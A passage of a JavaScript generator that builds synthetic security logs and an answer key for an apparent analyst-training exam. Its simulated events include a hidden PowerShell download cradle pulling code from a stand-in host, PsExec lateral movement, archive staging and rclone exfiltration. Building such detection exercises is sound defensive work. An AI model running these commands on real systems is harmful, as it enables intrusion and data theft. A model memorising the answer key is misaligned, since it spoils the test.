  winEvent(t + 3 * S, 'DC01', 4724, { TargetUserName: 'helpdesk_tmp', TargetDomainName: DOMAIN, SubjectUserName: 'j.okafor', SubjectDomainName: DOMAIN })
  winEvent(t + 87 * S, 'DC01', 4732, { TargetUserName: 'Administrators', TargetDomainName: 'Builtin', MemberName: 'CN=helpdesk_tmp,OU=Temp,DC=halcyon,DC=local', MemberSid: 'S-1-5-21-3471139045-1207786642-2901873364-4231', SubjectUserName: 'j.okafor', SubjectDomainName: DOMAIN })
  ans('s4.created_by', 'j.okafor')
  ans('s4.group', 'Administrators')
  ans('s4.change_id', 'CHG-2291')
  ans('s4.eventcode_create', '4720')
}

function encPS(s) {
  return Buffer.from(s, 'utf16le').toString('base64')
}

// S5: malicious macro document on FIN-WS07 (True Positive). Thu 5 Mar 09:41.
function scenarioMaldoc() {
  const host = 'FIN-WS07'
  const ip = hostByName[host].ip
  const user = `${DOMAIN}\\m.chen`
  const doc = 'Invoice_March_4471.docm'
  const docPath = `C:\\Users\\m.chen\\AppData\\Local\\Microsoft\\Windows\\INetCache\\Content.Outlook\\X7K2P9QZ\\${doc}`
  const url = 'http://198.51.100.88/a.ps1'
  const payload = `IEX (New-Object Net.WebClient).DownloadString('${url}')`
  const b64 = encPS(payload)
  const g = { outlook: guid(), word: guid(), cmd: guid(), ps: guid(), upd: guid() }
  const p = { outlook: 7712, word: 9024, cmd: 10336, ps: 4480, upd: 11204 }
  const t0 = at(3, 9, 41, 10, 337)
  const OFF = 'C:\\Program Files\\Microsoft Office\\root\\Office16\\'
  sysEvent(t0, host, 11, { ProcessGuid: g.outlook, ProcessId: p.outlook, Image: OFF + 'OUTLOOK.EXE', TargetFilename: docPath, User: user })
  sysEvent(t0 + 4100, host, 1, {
    ProcessGuid: g.word, ProcessId: p.word, Image: OFF + 'WINWORD.EXE', CommandLine: `"${OFF}WINWORD.EXE" /n "${docPath}" /o ""`,
    CurrentDirectory: 'C:\\Users\\m.chen\\Documents\\', User: user, IntegrityLevel: 'Medium', Hashes: `SHA256=${hashFor(OFF + 'WINWORD.EXE')}`,
    ParentProcessGuid: g.outlook, ParentProcessId: p.outlook, ParentImage: OFF + 'OUTLOOK.EXE', ParentCommandLine: `"${OFF}OUTLOOK.EXE"`,
  })
  const tCmd = at(3, 9, 41, 52, 119)
  const cmdLine = `cmd.exe /c powershell -nop -w hidden -enc ${b64}`
  sysEvent(tCmd, host, 1, {
    ProcessGuid: g.cmd, ProcessId: p.cmd, Image: 'C:\\Windows\\System32\\cmd.exe', CommandLine: cmdLine, CurrentDirectory: 'C:\\Users\\m.chen\\Documents\\',
    User: user, IntegrityLevel: 'Medium', Hashes: `SHA256=${hashFor('cmd.exe')}`, ParentProcessGuid: g.word, ParentProcessId: p.word,
    ParentImage: OFF + 'WINWORD.EXE', ParentCommandLine: `"${OFF}WINWORD.EXE" /n "${docPath}" /o ""`,
  })
  sysEvent(tCmd + 160, host, 1, {
    ProcessGuid: g.ps, ProcessId: p.ps, Image: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', CommandLine: `powershell  -nop -w hidden -enc ${b64}`,
    CurrentDirectory: 'C:\\Users\\m.chen\\Documents\\', User: user, IntegrityLevel: 'Medium', Hashes: `SHA256=${hashFor('powershell.exe')}`,
    ParentProcessGuid: g.cmd, ParentProcessId: p.cmd, ParentImage: 'C:\\Windows\\System32\\cmd.exe', ParentCommandLine: cmdLine,
  })
  sysEvent(tCmd + 1900, host, 3, {
    ProcessGuid: g.ps, ProcessId: p.ps, Image: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', User: user, Protocol: 'tcp', Initiated: 'true',
    SourceIp: ip, SourcePort: 52114, DestinationIp: '198.51.100.88', DestinationHostname: '', DestinationPort: 80,
  })
  fwLog(tCmd + 1950, { action: 'allow', src: ip, spt: 52114, dst: '198.51.100.88', dpt: 80, out: 412, in: 248_330, rule: 'OUT-WEB-DIRECT' })
  proxyLog(tCmd + 1960, { src: ip, result: 'TCP_MISS', status: 200, bytes: 248330, method: 'GET', url: url, user: 'm.chen', dstIp: '198.51.100.88', ctype: 'text/plain', ua: 'Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) WindowsPowerShell/5.1.19041.5486' })
  const dropped = 'C:\\Users\\m.chen\\AppData\\Roaming\\Microsoft\\updater.exe'
  const updHash = sha256Of('nss-malware-updater-v1')
  const tDrop = at(3, 9, 42, 5, 870)
  sysEvent(tDrop, host, 11, { ProcessGuid: g.ps, ProcessId: p.ps, Image: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', TargetFilename: dropped, User: user })
  sysEvent(tDrop + 2200, host, 1, {
    ProcessGuid: g.upd, ProcessId: p.upd, Image: dropped, CommandLine: `"${dropped}" --silent`, CurrentDirectory: 'C:\\Users\\m.chen\\AppData\\Roaming\\Microsoft\\',
    User: user, IntegrityLevel: 'Medium', Hashes: `SHA256=${updHash}`, ParentProcessGuid: g.ps, ParentProcessId: p.ps,
    ParentImage: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', ParentCommandLine: `powershell  -nop -w hidden -enc ${b64}`,
  })
  sysEvent(tDrop + 3100, host, 13, {
    EventType: 'SetValue', ProcessGuid: g.upd, ProcessId: p.upd, Image: dropped,
    TargetObject: 'HKU\\S-1-5-21-3471139045-1207786642-2901873364-1188\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\OneDriveUpdate',
    Details: `"${dropped}" --silent`, User: user,
  })
  // C2 check-ins until isolation at 10:30
  for (let t = tDrop + 9000; t < at(3, 10, 30); t += 120 * S + ri(-4000, 4000)) {
    sysEvent(t, host, 3, {
      ProcessGuid: g.upd, ProcessId: p.upd, Image: dropped, User: user, Protocol: 'tcp', Initiated: 'true',
      SourceIp: ip, SourcePort: ri(49152, 65535), DestinationIp: '203.0.113.140', DestinationHostname: 'cdn-sync.example', DestinationPort: 443,
    })
    fwLog(t + 40, { action: 'allow', src: ip, dst: '203.0.113.140', dpt: 443, out: ri(300, 450), in: ri(180, 260), rule: 'OUT-WEB-DIRECT' })
  }
  dnsLog(tDrop + 8800, ip, 'cdn-sync.example', 'A', 'NOERROR', '203.0.113.140')
  ans('s5.office_app', 'WINWORD.EXE')
  ans('s5.document', doc)
  ans('s5.parent_of_powershell', 'cmd.exe')
  ans('s5.download_url', url)
  ans('s5.dropped_file', dropped)
  ans('s5.persistence_value', 'OneDriveUpdate')
  ans('s5.sha256', updHash)
  ans('s5.c2_ip', '203.0.113.140')
  ans('s5.host', host)
  ans('s5.user', 'm.chen')
}

// S6: certutil download from internal repo by IT (Benign True Positive). Thu 5 Mar 13:20.
function scenarioCertutil() {
  const host = 'IT-WS02'
  const ip = hostByName[host].ip
  const t = at(3, 13, 20, 44, 210)
  const cl = 'certutil.exe  -urlcache -split -f http://sw.halcyon.local/tools/7z2409-x64.exe C:\\Temp\\7z2409-x64.exe'
  sysEvent(t, host, 1, {
    ProcessGuid: guid(), ProcessId: 6644, Image: 'C:\\Windows\\System32\\certutil.exe', CommandLine: cl, CurrentDirectory: 'C:\\Temp\\',
    User: `${DOMAIN}\\j.okafor`, IntegrityLevel: 'High', Hashes: `SHA256=${hashFor('certutil.exe')}`, ParentProcessGuid: guid(), ParentProcessId: 3108,
    ParentImage: 'C:\\Windows\\System32\\cmd.exe', ParentCommandLine: '"C:\\Windows\\system32\\cmd.exe"',
  })
  dnsLog(t - 300, ip, 'sw.halcyon.local', 'A', 'NOERROR', '10.10.3.15')
  sysEvent(t + 700, host, 3, {
    ProcessGuid: guid(), ProcessId: 6644, Image: 'C:\\Windows\\System32\\certutil.exe', User: `${DOMAIN}\\j.okafor`, Protocol: 'tcp', Initiated: 'true',
    SourceIp: ip, SourcePort: 50991, DestinationIp: '10.10.3.15', DestinationHostname: 'sw.halcyon.local', DestinationPort: 80,
  })
  sysEvent(t + 2400, host, 11, { ProcessGuid: guid(), ProcessId: 6644, Image: 'C:\\Windows\\System32\\certutil.exe', TargetFilename: 'C:\\Temp\\7z2409-x64.exe', User: `${DOMAIN}\\j.okafor` })
  ans('s6.domain', 'sw.halcyon.local')
  ans('s6.user', 'j.okafor')
  ans('s6.dest_ip', '10.10.3.15')
  ans('s6.host', host)
}

// S7: C2 beacon from OPS-WS12 every 60s (True Positive). Fri 6 Mar 07:00-16:00.
function scenarioBeacon() {
  const host = 'OPS-WS12'
  const ip = hostByName[host].ip
  const domain = 'cdn-sync.example'
  let n = 0
  let lastDns = 0
  const img = 'C:\\ProgramData\\Microsoft\\DeviceSync\\devsync.exe'
  const g = guid()
  for (let t = at(4, 7, 0, 3); t < at(4, 16, 0); t += 60 * S + ri(-3000, 3000)) {
    if (t - lastDns > 300 * S) {
      dnsLog(t - 80, ip, domain, 'A', 'NOERROR', '203.0.113.140')
      lastDns = t
    }
    fwLog(t, { action: 'allow', src: ip, dst: '203.0.113.140', dpt: 443, out: ri(300, 420), in: ri(190, 260), rule: 'OUT-WEB-DIRECT' })
    if (n % 15 === 0) {
      sysEvent(t, host, 3, {
        ProcessGuid: g, ProcessId: 8820, Image: img, User: `${DOMAIN}\\t.larsen`, Protocol: 'tcp', Initiated: 'true',
        SourceIp: ip, SourcePort: ri(49152, 65535), DestinationIp: '203.0.113.140', DestinationHostname: domain, DestinationPort: 443,
      })
    }
    n++
  }
  ans('s7.host', host)
  ans('s7.ip', ip)
  ans('s7.interval', '60')
  ans('s7.domain', domain)
  ans('s7.connections', n)
  ans('s7.process', 'devsync.exe')
}

// S8: DNS tunnelling-style TXT queries from HR-WS03 (True Positive). Fri 6 Mar 20:10.
function scenarioDnsTunnel() {
  const host = 'HR-WS03'
  const ip = hostByName[host].ip
  let n = 0
  for (let t = at(4, 20, 10, 2); t < at(4, 20, 25); t += ri(1500, 3200)) {
    const chunk = hex(48)
    dnsLog(t, ip, `${chunk}.${n}.d.cloudmetrics.example`, 'TXT', 'NOERROR', `"${hex(16)}"`)
    n++
  }
  ans('s8.host', host)
  ans('s8.qtype', 'TXT')
  ans('s8.domain', 'cloudmetrics.example')
  ans('s8.queries', n)
}

// S9: authorized vulnerability scan Sat 7 Mar 02:00 (Benign True Positive).
function scenarioScan() {
  const src = '10.10.5.50'
  const ports = [21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 443, 445, 1433, 3306, 3389, 5432, 5900, 5985, 8080, 8443]
  const targets = workstations.slice(0, 24).map((w) => w.ip)
  let t = at(5, 2, 0, 5)
  let n = 0
  for (const dst of targets) {
    for (const dpt of ports) {
      t += ri(80, 400)
      const open = [135, 139, 445, 3389, 5985].includes(dpt)
      fwLog(t, { action: open ? 'allow' : 'deny', src, dst, dpt, out: open ? ri(60, 300) : 0, in: open ? ri(60, 300) : 0, rule: open ? 'INT-ADMIN' : 'INT-WS-DENY' })
      n++
    }
  }
  ans('s9.scanner_ip', src)
  ans('s9.distinct_ports', ports.length)
  ans('s9.owner', 'd.whitlock')
  ans('s9.host', 'VULN-SCAN01')
}

// S10: outdated IE6 user agent posting to a gate (True Positive) - found via rex on proxy logs. Thu 5 Mar.
function scenarioOddUA() {
  const ip = hostByName['FIN-WS03'].ip
  let n = 0
  for (let t = at(3, 11, 2, 9); t < at(3, 17, 0); t += 7 * M + ri(-50000, 50000)) {
    proxyLog(t, {
      src: ip, result: 'TCP_MISS', status: 200, bytes: ri(180, 320), method: 'POST', url: 'http://198.51.100.61/gate.php', user: 'p.novak',
      dstIp: '198.51.100.61', ctype: 'text/html', ua: 'Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1)',
    })
    fwLog(t + 30, { action: 'allow', src: '10.10.0.5', dst: '198.51.100.61', dpt: 80, out: ri(500, 900), in: ri(180, 320), rule: 'OUT-PROXY' })
    n++
  }
  ans('s10.client_ip', ip)
  ans('s10.requests', n)
  ans('s10.uri_path', '/gate.php')
  ans('s10.user', 'p.novak')
}

// S12: Day 7 solo-shift exam - phishing -> valid account -> PsExec -> staging -> exfil. Sun 8 Mar.
function scenarioExam() {
  const d = 6
  const hr = hostByName['HR-WS01']
  // phishing click (credential harvest)
  const tPh = at(d, 8, 2, 31)
  dnsLog(tPh - 400, hr.ip, 'halcyon-hr-portal.example', 'A', 'NOERROR', '192.0.2.45')
  proxyLog(tPh, { src: hr.ip, result: 'TCP_MISS', status: 200, bytes: 18234, method: 'GET', url: 'http://halcyon-hr-portal.example/login?id=k.osei', user: 'k.osei', dstIp: '192.0.2.45', ctype: 'text/html', ua: benignUAs[1] })
  proxyLog(tPh + 41 * S, { src: hr.ip, result: 'TCP_MISS', status: 302, bytes: 512, method: 'POST', url: 'http://halcyon-hr-portal.example/login', user: 'k.osei', dstIp: '192.0.2.45', ctype: 'text/html', ua: benignUAs[1] })
  fwLog(tPh + 50, { action: 'allow', src: '10.10.0.5', dst: '192.0.2.45', dpt: 80, out: 2100, in: 18234, rule: 'OUT-PROXY' })
  // attacker uses creds via exposed RDP
  const atk = '203.0.113.200'
  const tIn = at(d, 8, 40, 9)
  winEvent(tIn - 900, 'JMP-01', 4624, { TargetUserName: 'k.osei', TargetDomainName: DOMAIN, LogonType: 3, IpAddress: atk, IpPort: 50112, WorkstationName: 'DESKTOP-Q7M2LKA', LogonProcessName: 'NtLmSsp', AuthenticationPackageName: 'NTLM', TargetLogonId: '0x51C0D1' })
  winEvent(tIn, 'JMP-01', 4624, { TargetUserName: 'k.osei', TargetDomainName: DOMAIN, LogonType: 10, IpAddress: atk, IpPort: 50118, WorkstationName: 'DESKTOP-Q7M2LKA', LogonProcessName: 'User32', AuthenticationPackageName: 'Negotiate', TargetLogonId: '0x51C2F7' })
  fwLog(tIn - 1000, { action: 'allow', src: atk, dst: '10.10.1.20', dpt: 3389, out: 9_400_000, in: 380_000, rule: 'IN-RDP-JMP' })
  // PsExec lateral movement to FS01
  const tPx = at(d, 8, 55, 40)
  const psx = 'C:\\Users\\k.osei\\Downloads\\PsExec64.exe'
  sysEvent(tPx - 60 * S, 'JMP-01', 11, { ProcessGuid: guid(), ProcessId: 5520, Image: 'C:\\Windows\\explorer.exe', TargetFilename: psx, User: `${DOMAIN}\\k.osei` })
  sysEvent(tPx, 'JMP-01', 1, {
    ProcessGuid: guid(), ProcessId: 7004, Image: psx, CommandLine: `${psx}  \\\\FS01 -accepteula -s cmd.exe`, CurrentDirectory: 'C:\\Users\\k.osei\\Downloads\\',
    User: `${DOMAIN}\\k.osei`, IntegrityLevel: 'High', Hashes: `SHA256=${sha256Of('psexec64')}`, ParentProcessGuid: guid(), ParentProcessId: 6120,
    ParentImage: 'C:\\Windows\\System32\\cmd.exe', ParentCommandLine: '"C:\\Windows\\system32\\cmd.exe"',
  })
  sysEvent(tPx + 400, 'JMP-01', 3, { ProcessGuid: guid(), ProcessId: 7004, Image: psx, User: `${DOMAIN}\\k.osei`, Protocol: 'tcp', Initiated: 'true', SourceIp: '10.10.1.20', SourcePort: 50777, DestinationIp: '10.10.1.30', DestinationHostname: 'FS01.halcyon.local', DestinationPort: 445 })
  winEvent(tPx + 900, 'FS01', 4624, { TargetUserName: 'k.osei', TargetDomainName: DOMAIN, LogonType: 3, IpAddress: '10.10.1.20', IpPort: 50777, WorkstationName: 'JMP-01', LogonProcessName: 'NtLmSsp', AuthenticationPackageName: 'NTLM', TargetLogonId: '0x9B10AA' })
  winEvent(tPx + 920, 'FS01', 4672, { SubjectUserName: 'k.osei', SubjectDomainName: DOMAIN, PrivilegeList: 'SeSecurityPrivilege SeBackupPrivilege SeRestorePrivilege SeTakeOwnershipPrivilege SeDebugPrivilege' })
  winEvent(tPx + 2100, 'FS01', 7045, { ServiceName: 'PSEXESVC', ImagePath: '%SystemRoot%\\PSEXESVC.exe', ServiceType: 'user mode service', StartType: 'demand start', AccountName: 'LocalSystem' }, 'System')
  const fsPs = guid()
  sysEvent(tPx + 2600, 'FS01', 1, {
    ProcessGuid: fsPs, ProcessId: 3880, Image: 'C:\\Windows\\PSEXESVC.exe', CommandLine: 'C:\\Windows\\PSEXESVC.exe', CurrentDirectory: 'C:\\Windows\\system32\\',
    User: 'NT AUTHORITY\\SYSTEM', IntegrityLevel: 'System', Hashes: `SHA256=${sha256Of('psexesvc')}`, ParentProcessGuid: guid(), ParentProcessId: 712,
    ParentImage: 'C:\\Windows\\System32\\services.exe', ParentCommandLine: 'C:\\Windows\\system32\\services.exe',
  })
  const fsCmd = guid()
  sysEvent(tPx + 2900, 'FS01', 1, {
    ProcessGuid: fsCmd, ProcessId: 4412, Image: 'C:\\Windows\\System32\\cmd.exe', CommandLine: '"cmd.exe"', CurrentDirectory: 'C:\\Windows\\system32\\',
    User: 'NT AUTHORITY\\SYSTEM', IntegrityLevel: 'System', Hashes: `SHA256=${hashFor('cmd.exe')}`, ParentProcessGuid: fsPs, ParentProcessId: 3880,
    ParentImage: 'C:\\Windows\\PSEXESVC.exe', ParentCommandLine: 'C:\\Windows\\PSEXESVC.exe',
  })
  // staging with 7-Zip
  const t7 = at(d, 9, 10, 26)
  const arch = 'C:\\PerfLogs\\q1.7z'
  const pw = 'Shipm3nt!Q1'
  sysEvent(t7, 'FS01', 1, {
    ProcessGuid: guid(), ProcessId: 5096, Image: 'C:\\Program Files\\7-Zip\\7z.exe', CommandLine: `"C:\\Program Files\\7-Zip\\7z.exe" a -t7z -mhe=on -p${pw} ${arch} D:\\Shares\\Finance\\*`,
    CurrentDirectory: 'C:\\Windows\\system32\\', User: 'NT AUTHORITY\\SYSTEM', IntegrityLevel: 'System', Hashes: `SHA256=${sha256Of('7z')}`,
    ParentProcessGuid: fsCmd, ParentProcessId: 4412, ParentImage: 'C:\\Windows\\System32\\cmd.exe', ParentCommandLine: '"cmd.exe"',
  })
  sysEvent(t7 + 3 * M + 12 * S, 'FS01', 11, { ProcessGuid: guid(), ProcessId: 5096, Image: 'C:\\Program Files\\7-Zip\\7z.exe', TargetFilename: arch, User: 'NT AUTHORITY\\SYSTEM' })
  // exfil with rclone
  const tEx = at(d, 9, 25, 2)
  const rc = 'C:\\PerfLogs\\rclone.exe'
  const rcG = guid()
  sysEvent(tEx - 40 * S, 'FS01', 11, { ProcessGuid: guid(), ProcessId: 4412, Image: 'C:\\Windows\\System32\\cmd.exe', TargetFilename: rc, User: 'NT AUTHORITY\\SYSTEM' })
  sysEvent(tEx, 'FS01', 1, {
    ProcessGuid: rcG, ProcessId: 6232, Image: rc, CommandLine: `${rc} copy ${arch} store:q1-drop --transfers 4 --no-check-certificate`,
    CurrentDirectory: 'C:\\PerfLogs\\', User: 'NT AUTHORITY\\SYSTEM', IntegrityLevel: 'System', Hashes: `SHA256=${sha256Of('rclone')}`,
    ParentProcessGuid: fsCmd, ParentProcessId: 4412, ParentImage: 'C:\\Windows\\System32\\cmd.exe', ParentCommandLine: '"cmd.exe"',
  })
  let total = 0
  for (let i = 0; i < 4; i++) {
    const out = 520_000_000 + i * 13_337_421
    total += out
    const t = tEx + (i + 1) * 4000
    sysEvent(t, 'FS01', 3, { ProcessGuid: rcG, ProcessId: 6232, Image: rc, User: 'NT AUTHORITY\\SYSTEM', Protocol: 'tcp', Initiated: 'true', SourceIp: '10.10.1.30', SourcePort: 61000 + i, DestinationIp: '198.51.100.200', DestinationHostname: 'store-q1.example', DestinationPort: 443 })
    fwLog(t + 7 * M, { action: 'allow', src: '10.10.1.30', spt: 61000 + i, dst: '198.51.100.200', dpt: 443, out, in: ri(900_000, 1_400_000), rule: 'OUT-WEB-DIRECT' })
  }
  dnsLog(tEx - 2 * S, '10.10.1.30', 'store-q1.example', 'A', 'NOERROR', '198.51.100.200')
  // persistence: new domain admin
  const tAdm = at(d, 9, 41, 50)
  winEvent(tAdm, 'DC01', 4720, { TargetUserName: 'svc_backup2', TargetDomainName: DOMAIN, SubjectUserName: 'k.osei', SubjectDomainName: DOMAIN, SamAccountName: 'svc_backup2', UserAccountControl: '%%2080 %%2082 %%2084' })
  winEvent(tAdm + 2 * S, 'DC01', 4722, { TargetUserName: 'svc_backup2', TargetDomainName: DOMAIN, SubjectUserName: 'k.osei', SubjectDomainName: DOMAIN })
  winEvent(tAdm + 31 * S, 'DC01', 4728, { TargetUserName: 'Domain Admins', TargetDomainName: DOMAIN, MemberName: 'CN=svc_backup2,CN=Users,DC=halcyon,DC=local', MemberSid: 'S-1-5-21-3471139045-1207786642-2901873364-4302', SubjectUserName: 'k.osei', SubjectDomainName: DOMAIN })

  ans('exam.phish_domain', 'halcyon-hr-portal.example')
  ans('exam.phish_user', 'k.osei')
  ans('exam.attacker_ip', atk)
  ans('exam.logon_type', '10')
  ans('exam.lateral_host', 'FS01')
  ans('exam.service_name', 'PSEXESVC')
  ans('exam.archive', arch)
  ans('exam.archive_password', pw)
  ans('exam.exfil_tool', 'rclone.exe')
  ans('exam.exfil_ip', '198.51.100.200')
  ans('exam.exfil_bytes', total)
  ans('exam.new_account', 'svc_backup2')
  ans('exam.new_group', 'Domain Admins')
}

// ---------------------------------------------------------------- run
for (let d = 0; d < 7; d++) noiseDay(d)
scenarioSvcPrint()
scenarioRdpBrute()
scenarioSpray()
scenarioNewAdmin()
scenarioMaldoc()
scenarioCertutil()
scenarioBeacon()
scenarioDnsTunnel()
scenarioScan()
scenarioOddUA()
scenarioExam()

// derived answers that depend on the whole dataset
const byT = (a, b) => a._t - b._t
win.sort(byT); sysmon.sort(byT); fw.sort(byT); dns.sort(byT); proxy.sort(byT)

ans('d1.win_events', win.length)
ans('d1.sysmon_hosts', new Set(sysmon.map((e) => e.Computer)).size)
ans('d1.network_other_sourcetype', 'nss:dns')
// failed logons per UTC hour on 2026-03-03
{
  const counts = {}
  for (const e of win) if (e.EventCode === 4625 && e._t >= dayStart(1) && e._t < dayStart(2)) {
    const h = new Date(e._t).getUTCHours()
    counts[h] = (counts[h] || 0) + 1
  }
  const top = Object.entries(counts).sort((a, b) => b[1] - a[1])[0]
  ans('d4.peak_hour', String(top[0]).padStart(2, '0'))
}
// top talker by bytes_out
{
  const sum = {}
  for (const f of fw) {
    const m = /src=(\S+).* bytes_out=(\d+)/.exec(f.line)
    sum[m[1]] = (sum[m[1]] || 0) + Number(m[2])
  }
  const top = Object.entries(sum).sort((a, b) => b[1] - a[1])[0]
  ans('d4.top_talker_ip', top[0])
  ans('d4.top_talker_host', allHosts.find((h) => h.ip === top[0])?.host || '?')
}
// top failed-logon source (for the saved report check)
{
  const c = {}
  for (const e of win) if (e.EventCode === 4625) c[e.IpAddress] = (c[e.IpAddress] || 0) + 1
  const top = Object.entries(c).sort((a, b) => b[1] - a[1])[0]
  ans('d4.top_failed_src', top[0])
  ans('d4.top_failed_src_count', top[1])
}

// knowledge answers (graded the same way as data answers)
Object.assign(answers, {
  'k.attack_bruteforce': 'T1110.001',
  'k.attack_spray': 'T1110.003',
  'k.attack_attachment': 'T1566.001',
  'k.attack_powershell': 'T1059.001',
  'k.attack_runkey': 'T1547.001',
  'k.attack_web_c2': 'T1071.001',
  'k.attack_dns_c2': 'T1071.004',
  'k.cyberchef_recipe': 'From Base64',
})

// ---------------------------------------------------------------- write
fs.mkdirSync(OUT_DATA, { recursive: true })
fs.mkdirSync(OUT_LOOKUPS, { recursive: true })
const gz = (file, lines) => {
  const buf = zlib.gzipSync(Buffer.from(lines.join('\n') + '\n'), { level: 9, mtime: 0 })
  // zero the gzip header mtime for reproducible output
  buf.writeUInt32LE(0, 4)
  fs.writeFileSync(path.join(OUT_DATA, file), buf)
  return buf.length
}
const strip = (e) => {
  const { _t, ...rest } = e
  return JSON.stringify(rest)
}
const sizes = {
  'wineventlog.json.gz': gz('wineventlog.json.gz', win.map(strip)),
  'sysmon.json.gz': gz('sysmon.json.gz', sysmon.map(strip)),
  'dns.json.gz': gz('dns.json.gz', dns.map(strip)),
  'firewall.log.gz': gz('firewall.log.gz', fw.map((f) => f.line)),
  'proxy.log.gz': gz('proxy.log.gz', proxy.map((p) => p.line)),
}

const csv = (rows, cols) => [cols.join(','), ...rows.map((r) => cols.map((c) => `"${String(r[c] ?? '').replaceAll('"', '""')}"`).join(','))].join('\n') + '\n'
fs.writeFileSync(path.join(OUT_LOOKUPS, 'nss_assets.csv'), csv(allHosts.map((h) => ({ ...h, fqdn: `${h.host.toLowerCase()}.halcyon.local` })), ['host', 'ip', 'fqdn', 'role', 'dept', 'owner', 'crit']))
fs.writeFileSync(path.join(OUT_LOOKUPS, 'nss_identities.csv'), csv(users.map((u) => ({ ...u, admin: u.admin ? 'yes' : 'no', workstation: u.host || '' })), ['user', 'name', 'dept', 'title', 'admin', 'workstation']))

const expected = {
  generatedFor: '2026-03-02..2026-03-08',
  indexes: {
    wineventlog: win.length,
    sysmon: sysmon.length,
    network: fw.length + dns.length,
    proxy: proxy.length,
  },
}
fs.writeFileSync(path.join(ROOT, 'grader', 'expected.json'), JSON.stringify(expected, null, 2) + '\n')
fs.writeFileSync(path.join(ROOT, 'tools', '.answer-key.json'), JSON.stringify(answers, null, 2) + '\n')

console.log('events:', expected.indexes)
console.log('gz bytes:', sizes)
console.log('answers:', Object.keys(answers).length)
